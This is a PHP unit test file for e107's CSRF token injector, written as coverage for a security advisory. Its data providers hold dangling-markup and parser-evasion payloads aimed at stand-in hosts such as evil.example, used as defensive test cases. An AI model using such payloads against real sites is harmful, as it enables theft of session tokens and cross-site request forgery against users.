<?php
/*
 * e107 website system
 *
 * Copyright (C) 2008-2026 e107 Inc (e107.org)
 * Released under the terms and conditions of the
 * GNU General Public License (http://www.gnu.org/licenses/gpl.txt)
 */

/**
 * Coverage for GHSA-72q5-94gw-prww.
 *
 * The injector runs over every finished HTML page, so a mistake here is not a
 * cosmetic one: writing into a textarea corrupts what the operator saves, and
 * writing into an off-site form hands the session's CSRF token to a third party.
 */
class e_token_injectorTest extends \Codeception\Test\Unit
{
	use \Test\ProcessorTime;

	const TOKEN = 'abcdef0123456789abcdef0123456789';

	private $hosts = array('example.com');

	protected function _before()
	{
		e107::getInstance();
		require_once(e_HANDLER . 'token_injector_handler.php');
	}

	private function inject($html)
	{
		return e_token_injector::inject($html, self::TOKEN, $this->hosts);
	}

	private function assertInjected($html)
	{
		$this->assertStringContainsString(self::field(), $this->inject($html));
	}

	private function assertNotInjected($html)
	{
		$this->assertStringNotContainsString('name="e-token"', $this->inject($html));
	}

	private function assertTokenCount($expected, $out)
	{
		$this->assertSame($expected, substr_count($out, 'name="e-token"'));
	}

	private static function field()
	{
		return '<input type="hidden" name="e-token" value="' . self::TOKEN . '" />';
	}

	private function underLocale($locale, $assertions)
	{
		$previous = setlocale(LC_CTYPE, 0);

		if(setlocale(LC_CTYPE, $locale . '.UTF-8', $locale . '.utf8') === false)
		{
			self::markTestSkipped('No ' . $locale . ' locale is installed.');
		}

		try
		{
			$assertions();
		}
		finally
		{
			setlocale(LC_CTYPE, $previous);
		}
	}

	public function testPostFormGetsTheToken()
	{
		$this->assertInjected('<form method="post" action="/admin.php"><input name="a" /></form>');
	}

	public function testTokenLandsInsideTheForm()
	{
		$out = $this->inject('<form method="post"><table><tr><td>x</td></tr></table></form>');

		$this->assertSame(
			'<form method="post">' . self::field() . '<table><tr><td>x</td></tr></table></form>',
			$out
		);
	}

	public function testMethodIsMatchedCaseInsensitivelyAndUnquoted()
	{
		$this->assertInjected('<form method="POST">x</form>');
		$this->assertInjected('<form method=post>x</form>');
		$this->assertInjected("<form\n\tmethod='post'\n\taction='/x'>x</form>");
	}

	public function testTheTokenStaysOutOfForeignFormsWhateverTheLocale()
	{
		$this->underLocale('tr_TR', function ()
		{
			$this->assertNotInjected('<form method="post" action="MAILTO:someone@evil.example"><input name="a" /></form>');
			$this->assertNotInjected('<form method="post" ACTION="https://evil.example/collect"><input name="a" /></form>');
			$this->assertNotInjected('<TITLE><form method="post" action="/x"></title>');
			$this->assertNotInjected('<SCRIPT><!--<SCRIPT></SCRIPT><form method="post" action="/x"></SCRIPT>');
			$this->assertInjected('<SCRIPT>var t = 1;</script><form method="post" action="/x">a</form>');
			$this->assertInjected('<TITLE>t</TITLE><IFRAME></IFRAME><NOSCRIPT></NOSCRIPT><SCRIPT><!--<SCRIPT></SCRIPT>--></SCRIPT><form method="post" action="/x">a</form>');
		});
	}

	public function testGetFormIsLeftAlone()
	{
		$this->assertNotInjected('<form method="get" action="/search.php"><input name="q" /></form>');
	}

	public function testFormWithNoMethodIsLeftAlone()
	{
		$this->assertNotInjected('<form action="/search.php"><input name="q" /></form>');
	}

	public function testLookalikeAttributesDoNotCount()
	{
		$this->assertNotInjected('<form data-method="post" method="get">x</form>');
		$this->assertInjected('<form data-method="get" method="post">x</form>');
	}

	/**
	 * @dataProvider formTagsReadAttributeByAttribute
	 * @param string $tag
	 * @param bool   $tokenised
	 */
	public function testAFormIsJudgedByTheAttributesABrowserReads($tag, $tokenised)
	{
		$this->assertTokenCount($tokenised ? 1 : 0, $this->inject($tag . 'a</form>'));
	}

	public function formTagsReadAttributeByAttribute()
	{
		return array(
			'method inside another value' => array('<form title="method=post" action="/search.php">', false),
			'action inside another value' => array('<form method="post" title="action=/x" action="https://elsewhere.example/">', false),
			'address inside another value, and no action' => array('<form method="post" title="action=https://elsewhere.example/">', true),
			'a second method' => array('<form method="get" method="post" action="/x">', false),
			'a second action' => array('<form method="post" action="https://elsewhere.example/" action="/x">', false),
			'a second action after a same-site one' => array('<form method="post" action="/x" action="https://elsewhere.example/">', true),
			'a second method spelled in another case' => array('<form METHOD="post" method="get" action="/x">', true),
			'a method with more than the keyword' => array('<form method="post x" action="/x">', false),
			'a method with a space before the keyword' => array('<form method=" post" action="/x">', false),
			'a method written with a character reference' => array('<form method="&#112;ost" action="/x">', true),
			'an off-site action after four other attributes' => array('<form method="post" class="a" id="b" title="c" action="https://elsewhere.example/">', false),
			'a second method after four other attributes' => array('<form class="a" id="b" title="c" method="get" method="post" action="/x">', false),
			'a method and an action after four other attributes' => array('<form class="a" id="b" title="c" data-d="d" method="post" action="/x">', true),
		);
	}

	/**
	 * The one that costs data rather than security. The language-file editor and
	 * several plugin admin areas put form markup inside a textarea, and an input
	 * written in there is saved back into the content.
	 */
	public function testFormInsideATextareaIsNeverTouched()
	{
		$html = '<textarea name="body"><form method="post" action="/x">inner</form></textarea>';

		$this->assertSame($html, $this->inject($html));
	}

	public function testTextareaDoesNotSuppressALaterForm()
	{
		$out = $this->inject('<textarea><form method="post">a</form></textarea><form method="post">b</form>');

		$this->assertTokenCount(1, $out);
		$this->assertStringContainsString('<textarea><form method="post">a</form></textarea>', $out);
	}

	public function testFormInsideAScriptIsNeverTouched()
	{
		$html = '<script>var markup = \'<form method="post" action="/x">\';</script>';

		$this->assertSame($html, $this->inject($html));
	}

	public function testFormInsideAnHtmlCommentIsNeverTouched()
	{
		$html = '<!-- <form method="post" action="/x">old</form> -->';

		$this->assertSame($html, $this->inject($html));
	}

	/**
	 * A lazy quantifier costs one backtrack per character, so a page carrying a
	 * large inline script used to blow pcre.backtrack_limit and quietly leave the
	 * whole page untouched.
	 */
	public function testALargeInlineScriptDoesNotDefeatThePass()
	{
		$html = '<script>' . str_repeat('a', 2000000) . '</script><form method="post">x</form>';

		$this->assertInjected($html);
	}

	public function testSameOriginActionsAreAccepted()
	{
		$this->assertInjected('<form method="post" action="">x</form>');
		$this->assertInjected('<form method="post" action="?mode=x">x</form>');
		$this->assertInjected('<form method="post" action="#">x</form>');
		$this->assertInjected('<form method="post" action="/e107_admin/users.php">x</form>');
		$this->assertInjected('<form method="post" action="relative/path.php">x</form>');
		$this->assertInjected('<form method="post" action="//example.com/x">x</form>');
		$this->assertInjected('<form method="post" action="https://example.com/x">x</form>');
		$this->assertInjected('<form method="post" action="http://EXAMPLE.COM./x">x</form>');
		$this->assertInjected('<form method="post" action="https://example.com:443/x">x</form>');
	}

	public function testOffOriginActionsAreRefused()
	{
		$this->assertNotInjected('<form method="post" action="https://evil.example.net/pay">x</form>');
		$this->assertNotInjected('<form method="post" action="//evil.example.net/pay">x</form>');
		$this->assertNotInjected('<form method="post" action="https://user@evil.example.net/pay">x</form>');
		$this->assertNotInjected('<form method="post" action="https://example.com.evil.net/pay">x</form>');
		$this->assertNotInjected('<form method="post" action="https://example.com:8443/x">x</form>');
	}

	public function testBackslashActionsAreRefused()
	{
		$this->assertNotInjected('<form method="post" action="\\\\evil.example.net/pay">x</form>');
		$this->assertNotInjected('<form method="post" action="/\\evil.example.net/pay">x</form>');
	}

	public function testNonHttpSchemesAreRefused()
	{
		$this->assertNotInjected('<form method="post" action="mailto:someone@example.com">x</form>');
		$this->assertNotInjected('<form method="post" action="javascript:submitIt()">x</form>');
		$this->assertNotInjected('<form method="post" action="ftp://example.com/x">x</form>');
		$this->assertNotInjected('<form method="post" action="data:text/html,x">x</form>');
	}

	/**
	 * @dataProvider entityEncodedOffOriginActions
	 * @param string $action action attribute, as written
	 */
	public function testEntityEncodedOffOriginActionIsRefused($action)
	{
		$this->assertNotInjected('<form method="post" action="' . $action . '">x</form>');
	}

	public function entityEncodedOffOriginActions()
	{
		return array(
			'numeric references' => array('&#47;&#47;evil.example.net/pay'),
			'a reference HTML 4 does not name' => array('&sol;&sol;evil.example.net/pay'),
			'a numeric reference without its semicolon' => array('&#47&#47evil.example.net/pay'),
			'a reference to a control character first' => array('&#12;//evil.example.net/pay'),
		);
	}

	/**
	 * Browsers strip tab, carriage return and newline from anywhere in a URL, and every control character and space from either end.
	 */
	public function testControlCharactersInTheActionDoNotHideTheHost()
	{
		$this->assertNotInjected("<form method=\"post\" action=\"htt\np://evil.example.net/pay\">x</form>");
		$this->assertNotInjected("<form method=\"post\" action=\"//evil.\texample.net/pay\">x</form>");
		$this->assertNotInjected("<form method=\"post\" action=\"\f//evil.example.net/pay\">x</form>");
		$this->assertNotInjected("<form method=\"post\" action=\"\x01//evil.example.net/pay\">x</form>");
	}

	public function testAnAmpersandInTheQueryOrFragmentKeepsTheToken()
	{
		$this->assertInjected('<form method="post" action="/x.php?a=1&amp;b=2&c">x</form>');
		$this->assertInjected('<form method="post" action="/x.php#a&amp;b">x</form>');
	}

	public function testAGreaterThanInsideAnAttributeDoesNotSplitTheTag()
	{
		$this->assertStringContainsString('title="a>b"><input type="hidden" name="e-token"', $this->inject('<form method="post" action="/x" title="a>b">y</form>'));
		$this->assertStringContainsString("title='a>b'><input type=\"hidden\" name=\"e-token\"", $this->inject("<form method=\"post\" action=\"/x\" title='a>b'>y</form>"));
	}

	public function testTokenIsPublishedInTheDocumentHead()
	{
		$out = $this->inject('<html><head><title>t</title></head><body>x</body></html>');

		$this->assertStringContainsString('<meta name="e-token" content="' . self::TOKEN . '" />', $out);
		$this->assertLessThan(strpos($out, '</head>'), strpos($out, '<meta name="e-token"'));
	}

	public function testPageWithoutAHeadIsStillSafe()
	{
		$out = $this->inject('<form method="post">x</form>');

		$this->assertStringNotContainsString('<meta', $out);
	}

	public function testTokenIsEscapedForAnAttribute()
	{
		$out = e_token_injector::inject('<form method="post">x</form>', 'a"b<c', $this->hosts);

		$this->assertStringContainsString('value="a&quot;b&lt;c"', $out);
	}

	public function testPageWithNoFormIsReturnedUnchanged()
	{
		$html = '<div><p>nothing to do here</p></div>';

		$this->assertSame($html, $this->inject($html));
	}

	public function testEmptyContentIsReturnedUnchanged()
	{
		$this->assertSame('', e_token_injector::process(''));
	}

	/**
	 * The same output buffer carries RSS feeds and the sitemap. Injecting a hidden
	 * input into either produces invalid XML, so the gate has to hold before any
	 * form is even looked for.
	 *
	 * headers_list() is empty under CLI, which is exactly the path that falls back
	 * to default_mimetype, so the fallback is what this exercises.
	 */
	public function testNonHtmlResponsesAreSkipped()
	{
		$method = new \e107\Reflection\ReflectionMethod('e_token_injector', 'isHtmlResponse');

		$mimetype = ini_get('default_mimetype');

		try
		{
			foreach(array('text/html', 'text/html; charset=utf-8', 'application/xhtml+xml', '') as $type)
			{
				ini_set('default_mimetype', $type);
				$this->assertTrue($method->invoke(null), 'Should inject into: ' . var_export($type, true));
			}

			foreach(array('application/xml', 'text/xml', 'application/json', 'text/plain', 'application/rss+xml') as $type)
			{
				ini_set('default_mimetype', $type);
				$this->assertFalse($method->invoke(null), 'Should skip: ' . var_export($type, true));
			}
		}
		finally
		{
			ini_set('default_mimetype', $mimetype);
		}
	}

	/**
	 * process() is the gated wrapper. With no token defined there is nothing to
	 * inject and the page has to come back byte-identical.
	 */
	public function testProcessWithoutATokenIsAPassThrough()
	{
		if(defined('e_TOKEN') && !empty(e_TOKEN))
		{
			$this->markTestSkipped('e_TOKEN is defined for this run.');
		}

		$html = '<html><head></head><body><form method="post">x</form></body></html>';

		$this->assertSame($html, e_token_injector::process($html));
	}

	public function testHostListIsNormalised()
	{
		$hosts = e_token_injector::currentHosts();

		$this->assertIsArray($hosts);

		foreach($hosts as $host)
		{
			$this->assertSame(strtolower($host), $host);
		}
	}

	/**
	 * The scan must never start inside an attribute value.
	 *
	 * A browser reads `<script>` in an attribute as text, so the page renders
	 * exactly as its author intended and nothing looks wrong. The pass used to
	 * read it as the start of a script and skip forward to the theme's real
	 * `</script>`, swallowing every form in between and sending them out with no
	 * token. Anyone who can post HTML could switch off token injection for the
	 * rest of the page by accident.
	 */
	public function testAScriptTagInsideAnAttributeDoesNotSwallowLaterForms()
	{
		$html = '<div data-x="<script>">rendered fine</div>'
			. '<form method="post" action="/x">a</form>'
			. '<script>var a = 1;</script>';

		$this->assertInjected($html);
	}

	public function testACommentOpenerInsideAnAttributeDoesNotSwallowLaterForms()
	{
		$html = '<a title="<!--">x</a>'
			. '<form method="post" action="/x">a</form>'
			. '<!-- footer -->';

		$this->assertInjected($html);
	}

	public function testATextareaTagInsideAnAttributeDoesNotSwallowLaterForms()
	{
		$html = '<div data-y="<textarea>">x</div>'
			. '<form method="post" action="/x">a</form>'
			. '<textarea name="q">hi</textarea>';

		$this->assertInjected($html);
	}

	/**
	 * A browser ends a comment at `--!>` as well as at `-->`, so the pass has to
	 * agree with it about where the comment stops.
	 */
	public function testCommentClosedWithABangIsNotRunPast()
	{
		$html = '<!-- x --!><form method="post" action="/x">a</form><!-- y -->';

		$this->assertInjected($html);
		$this->assertNotInjected('<!-- x><img alt=\' --!><img alt=\'>\' src=\'https://evil.example/c?<form method=post action=/x>\'>');
	}

	/**
	 * `title="Don"t"` is the everyday way a tag ends up with unbalanced quotes.
	 * A browser ends the tag at the first ">"; so must this, rather than giving
	 * up on the tag and resuming the scan somewhere inside it.
	 */
	public function testATagWithUnbalancedQuotesDoesNotSuppressALaterForm()
	{
		$html = '<div title="Don"t">x</div><form method="post" action="/x">a</form>';

		$this->assertInjected($html);
	}

	public function testAFormTagWithUnbalancedQuotesStillGetsTheToken()
	{
		$this->assertInjected('<form method=post action=/x?a=b\'c><input value="y" /></form>');
	}

	/**
	 * The tag branches added for the cases above must not start matching things
	 * that are genuinely inside a script, a textarea or a comment.
	 */
	public function testMarkupInsideSkippedConstructsIsStillLeftAlone()
	{
		$html = '<script>var m = \'<div id="a"><form method="post" action="/x"></form></div>\';</script>'
			. '<textarea><div><form method="post" action="/y"></form></div></textarea>'
			. '<!-- <div><form method="post" action="/z"></form></div> -->';

		$this->assertSame($html, $this->inject($html));
	}

	public function testAPageOfOrdinaryTagsStillGetsExactlyOneTokenPerForm()
	{
		$html = str_repeat('<div class="a b" data-x="1">text</div>', 200)
			. '<form method="post" action="/a">1</form>'
			. str_repeat('<p><span>t</span></p>', 200)
			. '<form method="post" action="/b">2</form>';

		$this->assertTokenCount(2, $this->inject($html));
	}

	/**
	 * Openers a page never closes are read once, not once for every opener before them.
	 *
	 * @dataProvider openersThePageNeverCloses
	 * @param string $openers
	 */
	public function testAPageOfOpenersTakesAboutAsLongAsAPageOfTags($openers)
	{
		$page = function ($body)
		{
			return '<form method="post" action="/a">' . $body . '<form method="post" action="/b"></form>';
		};

		$took = self::leastProcessorTimes(function ($html)
		{
			$this->inject($html);
		}, array('openers' => $page($openers), 'tags' => $page(str_repeat('<b>x</b>', (int) (strlen($openers) / 8)))));

		self::assertLessThan(4, $took['openers'] / $took['tags'], json_encode($took));
		$this->assertStringContainsString('action="/a"><input type="hidden" name="e-token"', $this->inject($page($openers)));
	}

	public function openersThePageNeverCloses()
	{
		return array(
			'textareas' => array(str_repeat('<textarea>', 16000)),
			'scripts' => array(str_repeat('<script>', 16000)),
			'comments' => array(str_repeat('<!-- x>', 16000)),
			'tags after a stray quote' => array(str_repeat('<b ">"', 16000) . '"'),
			'textareas closed once by an end tag with an attribute' => array(str_repeat('<textarea>', 16000) . '</textarea x>'),
			'noscripts' => array(str_repeat('<noscript>', 16000)),
			'scripts with escaped text' => array(str_repeat('<script><!--<script>', 8000)),
			'scripts closed once by an end tag with an attribute' => array(str_repeat('<script>', 16000) . '</script x>'),
			'nested script start tags in escaped text' => array('<script>' . str_repeat('<!--<script>', 8000) . '-->'),
		);
	}

	/**
	 * A browser reads all that follows a textarea the page never closes as the textarea's text.
	 */
	public function testAFormAfterATextareaThePageNeverClosesIsLeftAlone()
	{
		$this->assertNotInjected('<textarea name="t"><form method="post" action="/x">a</form>');
	}

	public function testAFormTagThePageNeverClosesIsLeftAlone()
	{
		$this->assertNotInjected('<form method="post" action="/x" title="a>b');
		$this->assertNotInjected("<form method=\"post\" action=\"/x\" title='a>b");
	}

	public function testAQuoteThatDoesNotFollowAnEqualsSignOpensNoValue()
	{
		$this->assertInjected('<b ">"<form method="post" action="/x">a</form>');
	}

	public function testAnEmptyCommentEndsWhereABrowserEndsIt()
	{
		$this->assertInjected('<!--><form method="post" action="/x">a</form><!-- footer -->');
		$this->assertInjected('<!---><form method="post" action="/x">a</form><!-- footer -->');
	}

	public function testAScriptOpenerInsideABogusCommentDoesNotSwallowLaterForms()
	{
		$this->assertInjected('<!x<script>><form method="post" action="/x">a</form><script>var a = 1;</script>');
		$this->assertInjected('<?x<script>><form method="post" action="/x">a</form><script>var a = 1;</script>');
		$this->assertInjected('</ x<script>><form method="post" action="/x">a</form><script>var a = 1;</script>');
	}

	public function testATagWhoseNameOnlyBeginsWithFormIsNoForm()
	{
		$out = $this->inject("<form-x method=\"post\"><formula method=\"post\"><form\v method=\"post\"><form method=\"post\" action=\"/x\">a</form>");

		$this->assertTokenCount(1, $out);
		$this->assertStringContainsString('<form method="post" action="/x"><input type="hidden" name="e-token"', $out);
	}

	/**
	 * @dataProvider equalsSignsThatOpenNoValue
	 * @param string $tag
	 */
	public function testAQuoteOpensAValueOnlyAfterAnAttributeNameAndItsEqualsSign($tag)
	{
		$this->assertNotInjected($tag . '<textarea name="t">"<form method="post" action="/x"></textarea>');
	}

	public function equalsSignsThatOpenNoValue()
	{
		return array(
			'vertical tab after the equals sign' => array("<b x=\v\">"),
			'second equals sign' => array('<b x==">'),
			'name that starts with an equals sign' => array('<p =">'),
			'equals sign in the tag name' => array('<a=">'),
			'equals sign straight after a quoted value' => array('<a b="c"=">'),
			'equals sign inside an unquoted value' => array('<a href=/x?a="b>'),
		);
	}

	/**
	 * @dataProvider tagsWithAVerticalTab
	 * @param string $tag
	 */
	public function testAVerticalTabInATagIsNoWhitespace($tag)
	{
		$this->assertNotInjected($tag);
	}

	public function tagsWithAVerticalTab()
	{
		return array(
			'in the tag name' => array("<b\v='x t='><img src='><iframe srcdoc='></iframe>&lt;img src=&#39;https://evil.example/c?<form method=post action=/x>&#39;&gt;'>"),
			'as an attribute name before an equals sign' => array("<img \v='>' src='https://evil.example/c?<form method=post action=/x>'>"),
			'as an attribute name' => array("<img \v src='https://evil.example/c?<form method=post action=/x>'>"),
			'at the start of an unquoted value' => array("<iframe x=\v=' srcdoc='></iframe>&lt;img src=&#39;https://evil.example/c?<form method=post action=/x>&#39;&gt;'></iframe>"),
			'inside an unquoted value' => array("<iframe alt=x\v=' srcdoc='></iframe>&lt;img src=&#39;https://evil.example/c?<form method=post action=/x>&#39;&gt;'></iframe>"),
		);
	}

	/**
	 * @dataProvider valuesWithWhitespaceAroundTheEqualsSign
	 * @param string $tag
	 */
	public function testWhitespaceAroundAnEqualsSignStillOpensAValue($tag)
	{
		$this->assertNotInjected($tag);
	}

	public function valuesWithWhitespaceAroundTheEqualsSign()
	{
		return array(
			'space after it' => array('<img src= \'https://evil.example/c?x><form method="post" action="/x">\'>'),
			'space before it' => array('<img src =\'https://evil.example/c?x><form method="post" action="/x">\'>'),
			'line breaks on both sides' => array("<img src\n=\n'https://evil.example/c?x><form method=\"post\" action=\"/x\">'>"),
		);
	}

	/**
	 * @dataProvider elementsWhoseTextIsNeverMarkup
	 * @param string $html
	 */
	public function testAFormInTheTextOfARawTextElementIsLeftAlone($html)
	{
		$this->assertNotInjected($html);
	}

	public function elementsWhoseTextIsNeverMarkup()
	{
		return array(
			'title' => array('<title><form method="post" action="/x"></title>'),
			'style' => array('<style>a{background:url(\'/x?<form method="post" action="/x">\')}</style>'),
			'xmp' => array('<xmp><form method="post" action="/x"></xmp>'),
			'iframe' => array('<iframe><form method="post" action="/x"></iframe>'),
			'noembed' => array('<noembed><form method="post" action="/x"></noembed>'),
			'noframes' => array('<noframes><form method="post" action="/x"></noframes>'),
			'plaintext' => array('<plaintext></plaintext><form method="post" action="/x">'),
			'noscript' => array('<noscript><form method="post" action="/x"></noscript>'),
			'textarea, past an end tag whose name only begins with its own' => array('<textarea></textarea-x><form method="post" action="/x"></textarea>'),
			'title, past an end tag whose name only begins with its own' => array('<title></title-x><form method="post" action="/x"></title>'),
			'iframe, past an end tag whose name only begins with its own' => array('<iframe></iframe-x><form method="post" action="/x"></iframe>'),
			'noscript, past an end tag whose name only begins with its own' => array('<noscript></noscript-x><form method="post" action="/x"></noscript>'),
			'script, past an end tag whose name only begins with its own' => array('<script></script-x><form method="post" action="/x"></script>'),
			'textarea, past the end tag of another such element' => array('<textarea></style><b title=\'</textarea><img alt=\'>\' src=\'https://evil.example/c?<form method=post action=/x>\'>'),
			'title, past the end tag of noscript' => array('<title></noscript><b title=\'</title><img alt=\'>\' src=\'https://evil.example/c?<form method=post action=/x>\'>'),
			'textarea, past an end tag followed by a vertical tab' => array("<textarea></textarea\v><b title='</textarea><img alt='>' src='https://evil.example/c?<form method=post action=/x>'>"),
			'script, after a start tag followed by a vertical tab' => array("<script\v><img src='https://evil.example/c?</script><form method=post action=/x>'>"),
			'script, past an end tag followed by a vertical tab' => array("<script></script\v><b title='</script><img alt='>' src='https://evil.example/c?<form method=post action=/x>'>"),
		);
	}

	/**
	 * @dataProvider namesThatOnlyBeginWithARawTextName
	 * @param string $tag
	 */
	public function testATagWhoseNameOnlyBeginsWithARawTextNameOpensNothing($tag)
	{
		$this->assertInjected($tag . '<form method="post" action="/x">a</form>');
	}

	public function namesThatOnlyBeginWithARawTextName()
	{
		return array(
			'textarea' => array('<textarea-x>'),
			'textarea followed by a vertical tab' => array("<textarea\v>"),
			'script' => array('<script-x>'),
			'title' => array('<title-bar>'),
			'style' => array('<style-x>'),
			'xmp' => array('<xmp-x>'),
			'iframe' => array('<iframe-x>'),
			'noembed' => array('<noembed-x>'),
			'noframes' => array('<noframes-x>'),
			'noscript' => array('<noscript-x>'),
			'plaintext' => array('<plaintext-x>'),
			'plaintext followed by a vertical tab' => array("<plaintext\v>"),
		);
	}

	/**
	 * A browser with scripting on reads noscript as text, so an end tag inside it opens no attribute value.
	 */
	public function testNoscriptIsReadAsABrowserWithScriptingOnReadsIt()
	{
		$this->assertNotInjected('<noscript></p title=\'</noscript><img src=\'https://evil.example/c?x><form method=post action=/x>\'>');
		$this->assertInjected('<noscript></p title="</noscript><form method="post" action="/x">a</form>">');
		$this->assertInjected('<noscript><textarea></noscript><form method="post" action="/x">a</form>');
	}

	/**
	 * @dataProvider scriptsWithEscapedText
	 * @param string $html
	 * @param bool   $tokenised
	 */
	public function testAScriptsEscapedTextEndsWhereABrowserEndsIt($html, $tokenised)
	{
		$this->assertTokenCount($tokenised ? 1 : 0, $this->inject($html));
	}

	public function scriptsWithEscapedText()
	{
		return array(
			'nested script start tag' => array('<script><!--<script></script><form method="post" action="/x"></script>', false),
			'end tag with a quote after a nested script' => array('<script><!--<script></script></p title=\'</script><img src=\'https://evil.example/c?x><form method=post action=/x>\'>', false),
			'document.write of a script' => array('<script><!-- document.write(\'<script src="a.js"></script>\'); //--></script><form method="post" action="/x">a</form>', true),
			'end tag in escaped text' => array('<script><!--</script><form method="post" action="/x">a</form>', true),
			'escaped text closed' => array('<script><!-- a --></script><form method="post" action="/x">a</form>', true),
			'escaped text closed at once' => array('<script><!--><script></script><form method="post" action="/x">a</form>', true),
			'escaped text closed at once by a dash' => array('<script><!---><script></script><form method="post" action="/x">a</form>', true),
			'escaped text closed inside a nested script start tag' => array('<script><!--<script>--></script><form method="post" action="/x">a</form><script></script>', true),
			'nested script start tag after escaped text closed' => array('<script><!-- --><script></script><img src=\'https://evil.example/c?</script><form method=post action=/x>\'>', false),
			'tag whose name only begins with script in escaped text' => array('<script><!--<scriptx></script><img src=\'https://evil.example/c?</script><form method=post action=/x>\'>', false),
			'nested script start tag followed by a vertical tab' => array("<script><!--<script\v></script><img src='https://evil.example/c?</script><form method=post action=/x>'>", false),
			'script start tag followed by a vertical tab before a nested one' => array("<script><!--<script\v><script></script><b title='</script><img alt='>' src='https://evil.example/c?<form method=post action=/x>'>", false),
			'end tag followed by a vertical tab in double-escaped text' => array("<script><!--<script></script\v></script><b title='</script><img alt='>' src='https://evil.example/c?<form method=post action=/x>'>", false),
		);
	}

	/**
	 * @dataProvider markupThatClosesWhatItOpens
	 * @param string $html
	 */
	public function testMarkupThatClosesWhatItOpensDoesNotSwallowLaterForms($html)
	{
		$this->assertInjected($html . '<form method="post" action="/x">a</form>');
	}

	public function markupThatClosesWhatItOpens()
	{
		return array(
			'opener inside a title' => array('<title>Use <textarea> for input</title>'),
			'comment opener inside a style' => array('<style>/* <!-- */</style>'),
			'end tag carrying a comment opener' => array('</p title="<!--">'),
			'end tag carrying a script opener' => array('</p title="<script>">'),
			'textarea end tag with a slash' => array('<textarea name="t"></textarea/>'),
			'textarea end tag with an attribute' => array('<textarea name="t"></textarea foo>'),
			'script end tag with a slash' => array('<script></script/>'),
			'textarea opener carrying its own end tag in a value' => array('<textarea title="a>b</textarea>c"></textarea>'),
			'many equals signs in one tag' => array('<a href=' . str_repeat('=', 200000) . '>l</a>'),
		);
	}

	/**
	 * A browser ignores a form start tag until the open form's </form>, and what follows belongs to the open form.
	 *
	 * @dataProvider formsAlreadyOpen
	 * @param string $open
	 */
	public function testAFormStartedWhileAnotherIsOpenGetsNoToken($open)
	{
		$this->assertNotInjected($open . '<form method="post" action="/x">a</form>');
	}

	public function formsAlreadyOpen()
	{
		return array(
			'off-site form' => array('<form method="post" action="https://evil.example/collect"><div>'),
			'GET form' => array('<form method="get" action="/search.php">'),
			'form whose element an end tag closed' => array('<div><form method="get" action="/search.php"></div>'),
			'form end tag in raw text' => array('<form method="get" action="/search.php"><style></form></style>'),
			'form end tag in a template' => array('<form method="get" action="/search.php"><template></form></template>'),
			'form end tag in noscript text' => array('<form method="get" action="/search.php"><noscript></form></noscript>'),
			'template start tag in noscript text' => array('<form method="get" action="/search.php"><noscript><template></noscript>'),
			'noscript end tag in a template' => array('<form method="get" action="/search.php"><template></noscript></form></template>'),
			'template end tag with no template open' => array('<form method="get" action="/search.php"></template>'),
			'tag whose name only begins with template' => array('<form method="get" action="/search.php"><template-x>'),
			'form end tag followed by a vertical tab' => array("<form method=\"get\" action=\"/search.php\"></form\v>"),
		);
	}

	public function testAFormAfterAClosedFormGetsItsToken()
	{
		$this->assertInjected('<form method="get" action="/search.php"></form data-x=">"><form method="post" action="/x">a</form>');
	}

	public function testAFormInATemplateLeavesTheNextFormItsToken()
	{
		$out = $this->inject('<template><form method="post" action="/t"></template><form method="post" action="/x">a</form>');

		$this->assertTokenCount(2, $out);
	}

	/**
	 * The scan clears a tag by its first two letters, so every element another branch reads must still reach that branch, in any letter case and under a Turkish locale.
	 *
	 * @dataProvider elementsTheScanReadsInEveryLetterCase
	 * @param string      $html
	 * @param string      $expected
	 * @param string|null $locale
	 */
	public function testEveryElementTheScanReadsReachesItsReadingInAnyLetterCase($html, $expected, $locale)
	{
		$check = function () use ($html, $expected)
		{
			$this->assertSame($expected, $this->inject($html));
		};

		if($locale === null)
		{
			$check();
		}
		else
		{
			$this->underLocale($locale, $check);
		}
	}

	public function elementsTheScanReadsInEveryLetterCase()
	{
		$field = self::field();
		$cases = array();

		foreach(array('form', 'template', 'textarea', 'style', 'xmp', 'noembed', 'noframes', 'title', 'iframe', 'noscript', 'script', 'plaintext') as $name)
		{
			$upper = strtr($name, 'abcdefghijklmnopqrstuvwxyz', 'ABCDEFGHIJKLMNOPQRSTUVWXYZ');
			$upperFirst = '';
			$lowerFirst = '';

			for($i = 0; $i < strlen($name); $i++)
			{
				$upperFirst .= ($i % 2) ? $name[$i] : $upper[$i];
				$lowerFirst .= ($i % 2) ? $upper[$i] : $name[$i];
			}

			foreach(array('lower case' => $name, 'upper case' => $upper, 'upper case first' => $upperFirst, 'lower case first' => $lowerFirst) as $spelling => $tag)
			{
				if($name === 'form')
				{
					$html = '<' . $tag . ' method="post" action="/a"></' . $tag . '><form method="post" action="/b">';
					$expected = '<' . $tag . ' method="post" action="/a">' . $field . '</' . $tag . '><form method="post" action="/b">' . $field;
				}
				elseif($name === 'template')
				{
					$html = '<form method="post" action="/a"><' . $tag . '><form method="post" action="/b"></form></' . $tag . '><form method="post" action="/c">';
					$expected = '<form method="post" action="/a">' . $field . '<' . $tag . '><form method="post" action="/b">' . $field . '</form></' . $tag . '><form method="post" action="/c">';
				}
				elseif($name === 'plaintext')
				{
					$html = '<' . $tag . '><form method="post" action="/x">';
					$expected = $html;
				}
				else
				{
					$html = '<' . $tag . '><form method="post" action="/in"></' . $tag . '><form method="post" action="/out">';
					$expected = $html . $field;
				}

				$cases[$name . ', ' . $spelling] = array($html, $expected, null);
				$cases[$name . ', ' . $spelling . ', Turkish locale'] = array($html, $expected, 'tr_TR');
			}
		}

		return $cases;
	}
}
